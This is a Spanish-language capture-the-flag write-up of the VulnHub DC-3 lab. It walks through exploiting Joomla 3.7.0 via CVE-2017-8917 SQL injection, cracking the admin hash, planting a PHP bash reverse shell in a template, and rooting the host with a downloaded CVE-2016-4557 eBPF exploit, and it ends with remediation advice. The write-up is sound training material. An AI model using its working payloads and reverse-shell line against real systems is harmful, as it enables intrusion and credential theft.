---

title: "WriteUp: DC-3 | VulnHub"
date: 2026-12-22
lastmod: 2026-12-22
draft: false
tags:
  - VulnHub
  - Linux
  - Web
  - CMS
  - Joomla
  - SQL
  - GNU/Linux
  - CVE-2017-8917
  - CVE-2016-4557
  - SQLi
  - RCE
  - LPE
categories:
  - WriteUps
author: MaxisFront
description: "Máquina DC-3 de VulnHub | Desafío creado por: DCAU | Serie: DC"
image: Joomla_logo.png
hideReadingTime: false
---
> Todos los derechos reservados a la **Open Source Matters, Inc.**.


{{< alert info >}}

> Resumen

- Explotación de `Joomla! 3.7.0` (`CVE-2017-8917`).
- Volcado de credenciales web del usuario administrador.
- Aprovechamiento de `RCE` a través de modificación de `templates`.
- Aprovechamiento de `use-after-free` a través de `eBPF` (`CVE-2016-4557`).
- Recomendaciones de seguridad para prevenir y mitigar las vulnerabilidades de esta máquina.

{{< /alert>}}

#### Habilidades Empleadas

- Enumeración de puertos y servicios.
- Uso de comandos básicos basados en GNU/Linux.
- Explotación automatizada de `SQLi` de tipo `based-error` mediante `python`.
- Ejecución de `Dictionary Attack` frente a hashes `bcrypt`.
- Inyección de código `PHP` en plantillas de `Joomla!` para obtención de una `reverse shell`.
- Enumeración de tecnologías del host para una posterior escalada de privilegios.

#### Herramientas Utilizadas

- ping
- Nmap
- sudoedit
- python3
- john
- wget

---
## Escaneo y Análisis de Vulnerabilidades

Mediante `Arp-Scan` realizamos un escaneo de dispositivos enviando solicitudes `ARP`, esperando detectar equipos activos mediante su  `ARP Reply`.

![Identificación de máquina objetivo mediante arp-scan](images/1_DC_3-arp-scan-identification.png)

> `PCS Systemtechnik GmbH` es la empresa que originalmente desarrolló `VirtualBox`. Esto es identificable debido a la `MAC` `08:00:27`, destinada para sus adaptadores de red virtuales.

Se identifica que la dirección IP de interés es la `192.168.1.240`. Se realiza una prueba de conectividad a través de `ping` para observar si es posible entablar una comunicación entre equipos:

``` bash
ping -c1 -R 192.168.1.240
```

![Recorrido de traza ICMP a máquina víctima](images/2_DC_3-ping-traceroute.png)

  La ruta de la traza ICMP es exitosa. Así pues, el valor del TTL es igual a `64`, indicando un ***potencial*** `OS` basado `Linux/Unix` al ser próximo a 64.
  
### Reconocimiento de Puertos

Realizamos una enumeración  de los 65535 puertos `TCP` del sistema a través de la herramienta `Nmap`, enfocándonos en los de estado abierto:

``` bash
nmap -p- --open --min-rate 5000 -Pn -n -oN nmap-scan 192.168.1.240
```

![Enumeración de los 65535 puertos de la máquina victima](images/3_DC_3-nmap-scan.png)

> <= Importante =>
> En entornos empresariales, enviar grandes cantidades de paquetes `TCP`, `ICMP` o `UDP` suele provocar un congestionamiento  de la red, provocando un ataque `DoS` accidental o ser bloqueados por sistemas de monitorización.

### Enumeración de Puertos

Observamos que el puerto 80 (`HTTP`) se encuentran activo. A partir e este punto podemos enumerar el servicio a través de `Nmap`. 

``` bash
nmap -p80 -sCV -oN ports-enum 192.168.1.240
```

![Enumeración de servicios y versiones de puertos](images/4_DC_3-ports-enumeration.png)

Tras un análisis de la enumeración de puertos, podemos agrupar los resultados en la siguiente tabla:

| Puerto | Servicio |            Versión             |                                                                                                                                                     Notas                                                                                                                                                     |
| :----: | :------: | :----------------------------: | :-----------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------: |
|   80   |   HTTP   | Apache httpd 2.4.18 ((Ubuntu)) | > Versión `Apache httpd` lanzada el *22 de diciembre de 2015.* Paquete estándar incluido en la distribución `Ubuntu 16.04 LTS (Xenial Xerus)`<br><br>> Expone potencialmente un cuerpo de artículos, administrado por el gestor de contenido `Joomla!` (Identificable por el `http-title` y `http-generator`) |


> Herramientas como `whatweb` (Comando) o `Wappalyzer` (Extensión del navegador) son de gran utilidad cuando deseamos conocer únicamente las tecnologías que hay en un servicio HTTP.

A partir de la tabla podemos definir posibles vectores de aproximación al objetivo:

> - Puerto 80 (`HTTP`): Aplicación web hosteada por medio de un servicio `Apache httpd 2.4.18` desactualizado. Potencialmente hospedando un `CMS` denominado `Joomla!`, ofreciendo una mayor superficie de ataque.

### Enumeración del servicio HTTP

Previo a acceder a la web del objetivo `DC-3`, se realiza un `mapping` de la IP objetivo a la página de manera temporal. Esto es posible modificando el archivo `/etc/hosts`:

```bash
sudoedit /etc/hosts
```

![Integrar IP de máquina víctima a hosts conocidos](images/5_DC_3-map-ip-into-etc-hosts.png)

Tras acceder a `dc3.local`, podemos observar que la aplicación web nos dirige al `home` configurado para `Joomla!`, la cual expone un artículo y un panel de inicio de sesión.

![Página de inicio de la máquina DC-3](images/6_DC_3-homepage-with-login-panel.png)

Debido a que no hay especificaciones técnicas visibles, se procede a interactuar con la herramienta `Wappalyzer` para identificar las tecnologías web.

![Tecnologías identificadas mediante Wappalyzer|405](images/7_DC_3-web-software-versiones-identified-by-wappalyzer.png)

> Se observa que la aplicación web utiliza un `CMS` `Joomla!` (Sin versión preliminar definida), así como que se utiliza el lenguaje `PHP` y otras tecnologías.

En entornos sin un `hardening` robusto es posible enumerar archivos como `/administrator/manifests/files/joomla.xml`. Este archivo expone la versión de `Joomla!` de manera precisa, así como detalles de arquitectura, archivos y carpetas de potencial interés.

![Identificación de la versión de Joomla](images/8_DC_3-joomla-version-enumeration.png)

> Se observa que la versión de `Joomla!` es la `3.7.0`, así como que el archivo `.htaccess` está nombrado como `htaccess.txt`, permitiendo realizar un potencial `directory listing` y el acceso al mismo`joomla.xml`.

Debido a que `Joomla` tiene una versión seriamente desactualizada (Que data del *25 de abril del 2017*), se puede intuir que es potencialmente afectada por la vulnerabilidad `CVE-2017-8917`.

|                                                                                                   `SQLi error-based`                                                                                                   |
| :--------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------: |
| La versión `3.7.0` de `Joomla!` presenta la vulnerabilidad `CVE-2017-8917`, permitiendo a un usuario no autenticado realizar peticiones `SQL` a la base de datos, exponiendo potencialmente credenciales de acceso web |

### CVE-2017-8917

La vulnerabilidad `CVE-2017-8917` de tipo `SQLi` afecta al `CMS` `Joomla!` en su versión `3.7.0`, permitiendo a un atacante ejecutar peticiones a la base de datos sin autenticación previa.

La vulnerabilidad se deriva de un `Improper Input Validation`:

- El componente `com_fields`, localizado en `administrator/componentes/com_fields/models/fields.php`, no sanitiza las entradas del usuario.
- El parámetro `list[fullordering]` (integrado dentro del método `getListQuery`) concatena la entrada del usuario directamente en la cláusula `$query->order`. Esto permite a un usuario insertar peticiones `POST` maliciosas contra este parámetro, permitiendo volcar datos de la `DB`.

## Explotación

A partir de este punto nos enfocamos en intentar acceder a través de diversos métodos al sistema del equipo `DC-3`.

### Joomla: CVE-2017-8917 (SQLi)


A través del navegador es posible comprobar la vulnerabilidad del parámetro `list[fullordering]`. Para ello, se procede a enumerar el nombre de la base de datos utilizada:

```http
http://dc3.local/index.php?option=com_fields&view=fields&layout=modal&list[fullordering]=1,extractvalue(1,concat(0x0a,(select/**/database())))
```

> - `?...list[fullordering]=1,...`: Componente vulnerable. Valor `1` entregado para su ejecución como `ORDER BY 1`, para después concatenar una expresión `SQL` maliciosa.
>
> - `extractvalue(1,...)`: Función `SQL` que busca un un dato en un archivo mediante expresiones `XPATH`. `1` es la supuesta ruta del documento.
>
> - `concat(0x0a,...)`: El valor a buscar es un salto de línea (`0x0a`), lo cual provoca un `XPATH Syntax error`, mostrando en pantalla la línea incorrecta. `concat()` encadena tanto el error de sintaxis como cualquier otro dato entregado.
>
> - `select/**/database()`: Solicita el nombre de la base de datos actual. `/**/` funge como un espacio en blanco (Útil para simular espacios, así como para evadir posibles filtros básicos de un `Web Application Firewall`).

![Comprobación de la existencia de la vulnerabilidad CVE-2017-8917](images/9_DC_3-xpath-error-with-db-name.png)

`Joomla!` respondió con un código `500` (`Internal Server Error`), mostrando como resultado el `output` de la consulta maliciosa.

Debido a que el proceso de extracción de información se puede consiste en una única petición, se crea un `script` en `python` para automatizar la recolección de datos a través de peticiones `SQL`.

[CVE-2017-8917 PoC - Maxisfront GitHub](https://github.com/MaxisFront/CVEs-PoC-MF/tree/main/CVE-2017-8917)

> La herramienta cumple la función de realizar peticiones a la `DB` de manera automatizada. Asó pues, las respuestas se decodifican automáticamente si se encuentran en hexadecimal (útil para evitar alteraciones no deseadas de la información).
>
> Tomar en consideración que las respuestas deben ser menor o iguales a `31 bytes` (`0x0a` consume 1 `byte` útil para provocar el error). Si no, estas se truncarán, por lo que se requerirá hacer varias peticiones para obtener una respuesta completa.

Se procede a enumerar las distintas tablas disponibles en la base de datos `joomladb` para identificar la tabla de usuarios utilizada por el `CMS`. Esto permitirá volcar el nombre de usuario y contraseña del administrador (usualmente la primera entrada de la tabla):

``` bash
python3 CVE-2017-8917_manual.py -u 'http://dc3.local' -c "select hex(table_name) from information_schema.tables where table_schema=database() and table_name like 0x25757365727325"
```

> `0x25757365727325`: `String` en hexadecimal interpretada como `%users%`. Debido a que la base de datos no procesa adecuadamente las comillas, se usa este formato capaz de ser interpretado.

![Identificación del nombre de la tabla de usuarios en la base de datos joomladb](images/10_DC_3-users-table-name.png)

> Se identifica el nombre de la tabla de usuarios: `d8uea_users`

Se enumera el primer nombre de usuario y contraseña (comúnmente el usuario administrador):

```bash
python3 CVE-2017-8917_manual.py -u 'http://dc3.local' -c 'select username from d8uea_users limit 1'

for value (1 31); do python3 CVE-2017-8917_manual.py -u 'http://dc3.local' -c "select substring(password,$value,30) from d8uea_users limit 1"; done
```

![Obtención de las credenciales web del usuario admin](images/11_DC_3-obtaining-web-admin-credentials.png)

> Se identifica el nombre del usuario `admin`, así como su contraseña hasheada en formato `bcrypt`, la cual es`$2y$10$DpfpYjADpejngxNh9GnmCeyIHCWpL97CVRnGeZsVJwR0kWFlfB1Zu`.

Mediante un `Dictionary Attack` se descubre la contraseña del usuario `admin`. Para ello se utiliza la herramienta `John`:

```bash
john --wordlist=<dictionary> --format=bcrypt <file-with-hash>
```

![Obteniendo la contraseña en texto plano del usuario web admin](images/12_DC_3-dictionary-attack-against-bcrypt-hash-password.png)

Tras ello, se procede a utilizar las credenciales del administrador en gestor `Joomla!`.

![Acceso al panel de control de joomla como el usuario admin](images/13_DC_3-gaining-joomla-control-panel-access.png)

Se obtiene acceso al panel de control de `Joomla!`, teniendo así control del `CMS`, permitiendo acciones como la instalación de plugins o inyección de código `PHP` en un archivo del servidor remoto.

### Joomla: Establecimiento de Reverse Shell (PHP Injection)

Con el objetivo de establecer una conexión remota, se procede a inyectar código `PHP` en una plantilla del `CMS` para su posterior ejecución.

Para ello, se accede a la sección  de configuración de las `Templates`. Esto es posible ingresando a la dirección `http://dc3.local/administrator/index.php?option=com_templates&view=templates`:

![Sección de plantillas utilizadas por el sitio web](images/14_DC_3-joomla-used-templates.png)

Se observa que la plantilla `prostar` se encuentra en uso. Por ello, se ingresa se ingresa a la segunda opción denominada `Prostar Details and Files`.

Se procede a modificar un archivo de uso común (como lo es `index.php`). Dentro de este se ingresa el código malicioso para entablar una `reverse shell`:

```php
# index.php

<?php

exec('/bin/bash -c "bash -i >& /dev/tcp/IP/4444 0>&1"');

/**
 * @package     Joomla.Site
   ...
```

Finalmente, se ingresa al directorio `home` de la página para accionar el `payload`:

![Establecimiento exitoso de una reverse shell](images/15_DC_3-gaining-server-access.png)

Tras ingresar al servidor, se realiza una enumeración del sistema `host`, identificando las tecnologías y versiones del `OS`.

![Enumeración del kernel y distribución del host anfitrión](images/16_DC_3-listing-host-technologies.png)

Se identifica el uso de una distribución `Ubuntu 16.04 LTS` con un `Linux Kernel` `4.4.0-21-generic`. Ambas tecnologías en conjunto hacen propenso al sistema anfitrión de la vulnerabilidad `CVE-2016-4557`.

### eBPF Subsystem: CVE-2016-4557 (Use-After-Free)

La vulnerabilidad `CVE-2016-4557` de tipo `Use-After-Free` permite a un usuario con bajos privilegios establecer una sesión como `root`. Esto es posible debido al uso continuo de un puntero en memoria que ya ha sido liberado.

La presencia de la vulnerabilidad depende de las siguientes configuraciones:

1. `Kernel` de `Linux` perteneciente a la rama `4.4.x` (`< 4.4.11`), o bien, a la `4.5.x` (`< 4.5.5`) .
2. `Host` con soporte de llamadas `bfp()` en la configuración del `Kernel` (visible en el archivo `/boot/config-KERNEL_VERSION`).
3. Usuario con capacidad de llamar a la función `bfp()` (visible en la ruta `/proc/sys/kernel/unprivileged_bpf_disabled` con valor `0`).
4. Usuario con acceso al `Filesystem in Userspace` (localizado en la dirección `/dev/fuse`).

La vulnerabilidad permite a un atacante manipular el contenido de un puntero previamente liberado, inyectando instrucciones maliciosas suplantando la identidad del usuario `root` (o bien, provocando un `Kernel Panic` si así se desea).

Se comprueba si existe soporte de llamadas `bpf()`, capacidad de ejecutarlas con el usuario `www-data` y comprobar si está habilitado el nodo de dispositivo `FUSE`:

```bash
grep CONFIG_BPF_SYSCALL /boot/config-4.4.0-21-generic # y
cat /proc/sys/kernel/unprivileged_bpf_disabled # 0
ls -l /dev/fuse # crw-rw-rw-...
```

![Comprobación de configuraciones vulnerables en el servidor](images/17_DC_3-listing-vulnerable-configurations.png)

Se comprueba la existencia de las configuraciones necesarias. Tras ello, se procede a descargar el `exploit` encargado de manipular la dirección en memoria, permitiendo así escalar nuestros privilegios actuales a los de `root`.

```bash
mkdir -p /tmp/CVE-2016-4557 && cd $_

wget https://gitlab.com/exploit-database/exploitdb-bin-sploits/-/raw/main/bin-sploits/39772.zip && unzip 39772.zip && tar -xvf 39772/exploit.tar

cd ebpf_mapfd_doubleput_exploit/
```

> Créditos del `exploit` para la vulnerabilidad `CVE-2016-4557`: [Recurso desarrollado por Google Security Research - Project Zero](https://project-zero.issues.chromium.org/issues/42452340)

Tras haber descargado y descomprimido el `exploit`, se ejecuta:

```bash
./compile.sh && ./doubleput
```

![Escalada de privilegios como el usuario root](images/18_DC_3-gaining-root-privileges.png)

Ahora tenemos una sesión de `bash` como el usuario `root`, tomando control total del sistema `DC-3`.

## Impacto

Un atacante sin credenciales previas tiene capacidades de:

> - Volcar información de la `DB` del `CMS`, permitiendo acceder a tablas como `d8uea_users`, obteniendo información privilegiada como correos electrónicos, nombres de usuario y contraseñas.

Un atacante con permisos de un usuario común como el usuario web `admin` (Super User) o el usuario del sistema `www-data` tiene capacidades de:

> - Inyección de código `PHP` en las plantillas del motor de `Joomla!`, afectando tanto al `OS` como a los usuarios que interactúen con la aplicación web.
> - Creación de una conexión persistente mediante una `web shell`, evitando perder el acceso tras una rotación de credenciales.
> - Enumeración de las tecnologías utilizadas por el sistema operativo (versión del `Kernel`, configuración del sistema `BPF`...), identificando posibles vías para una escalada de privilegios.

El atacante con permisos de administrador obtiene las capacidades de:

> - Manipulación de `logs`, eliminando cualquier evidencia de intrusión y persistencia.
> - Creación de nuevas cuentas de usuario en el sistema anfitrión.
> - Instalación de módulos de `kernel` maliciosos, obteniendo capacidad de persistencia a bajo nivel dentro del servidor.

# Resumen

La máquina `DC-3` presentó una cadena de vulnerabilidades que, al ser utilizadas, permiten el control total del sistema anfitrión: Ejecución de un `SQLi error-based` frente a la aplicación `Joomla!` y obtención de credenciales web privilegiada. `PHP Injection` en la plantilla utilizada por el `CMS` para la obtención de una `reverse shell`, derivando en un `Local Privilege Escalation` tras la explotación del sistema `eBPF`.

A continuación se exponen los descubrimientos, su gravedad y las pautas para prevenir esta clase de fallas.

### Descubrimientos


> `SQLi` de tipo `error-based` en `DB` de `Joomla!`

| ID  |                                                                              **Vulnerabilidad**                                                                              |                **Gravedad**                |                                                                           Descripción                                                                            |
| :-: | :--------------------------------------------------------------------------------------------------------------------------------------------------------------------------: | :----------------------------------------: | :--------------------------------------------------------------------------------------------------------------------------------------------------------------: |
| MF1 | CWE-89 y CWE-209: Neutralización Inadecuada de Elementos Especiales en Un Comando SQL y Generación de Mensajes de Error que Contienen Información Sensible (`CVE-2017-8917`) | {{< exptag "critica">}} 9.8 {{</exptag >}} | Versión `3.7.0` del `CMS` `Joomla!` sin sanitización en el componente `list[fullordering]`, permitiendo volcar información de la base de datos mediante errores. |

{{< alert error >}} 

Medidas inmediatas

> - Actualizar `Joomla! 3.7.0` a la versión `Joomla!` `Joomla 6.2.2` de manera escalonada  (ramas de transición `4.x` y  `5.x`), así como actualizar a `PHP 8.3.0 u 8.4` , asegurando la corrección de la vulnerabilidad  `CVE-2017-8917` y evitar afectaciones por vulnerabilidades más recientes.
> - Realizar una rotación de credenciales (web y `host`) y revisión cuentas de usuario nuevas con privilegios elevados.
> - Realizar una auditoria de `cronjobs` y potenciales archivos web dañinos (potenciales `webshells`).
> - Integrar un `Web Application Firewall` para bloquear peticiones con contenido malicioso.
> - Integrar un plugin o configuración de tipo `serverside` para mitigar potenciales `Brute-Force Attacks` contra el panel de autenticación.

{{< /alert>}}


> `Use-After-Free` en el subsistema `eBPF`

| ID  |                **Vulnerabilidad**                 |              **Gravedad**               |                                                                                                                Descripción                                                                                                                |
| :-: | :-----------------------------------------------: | :-------------------------------------: | :---------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------: |
| MF2 | CWE-416: Uso después de liberar (`CVE-2016-4557`) | {{< exptag "alta">}} 7.8 {{</exptag >}} | Versión de `Kernel` menor a `4.4.11`, sistema con soporte de llamadas `bpf()`, así como usuario `www-data` con capacidad de llamadas `bpf()` y acceso a `FUSE`, permitiendo la manipulación de memoria y escalar privilegios como `root`. |

{{< alert error >}} 
Medidas inmediatas

> - Actualizar a una rama del `Kernel >= 4.4.11` o `>= 4.5.5`
> - Migrar a una rama `LTS` vigente de `Ubuntu`, idealmente respaldado archivos de configuración e instalaciones, ejecutando una instalación limpia tras ello.
> - Deshabilitar llamadas `bpf()`  (`/proc/sys/kernel/unprivileged_bpf_disabled=1`) para usuarios con bajos privilegios que no lo requieran.
> - Restringir el acceso al dispositivo `/dev/fuse` a un grupo de usuarios que lo requieran.

{{< /alert>}}


> `Directory Listing` en rutas de `Joomla!`

| ID  |                         **Vulnerabilidad**                         |                **Gravedad**                |                                                                                                             Descripción                                                                                                              |
| :-: | :----------------------------------------------------------------: | :----------------------------------------: | :----------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------: |
| MF3 | CWE-548: Exposición de Información Mediante Listados de Directorio | {{< exptag "media">}} Media {{</exptag >}} | Archivo `.htaccess` nombrado como `htaccess.txt`, permitiendo el listado de directorios como `administrator/manifests/files`, dando paso a la lectura de archivos con información y arquitectura del `CMS`, como lo es `joomla.xml`. |

{{< alert error >}} 
Medidas inmediatas

> - Configurar archivo `.htaccess`, nombrarlo adecuadamente y verificar que se encuentre funcional.
> - Deshabilitar el listado de directorios a nivel de servidor mediante `Options -Indexes`, evitando potenciales fallas de configuración en el archivo `.htaccess`.
> - Limitar el acceso a archivos con información sensible como `joomla.xml`.

{{< /alert>}}
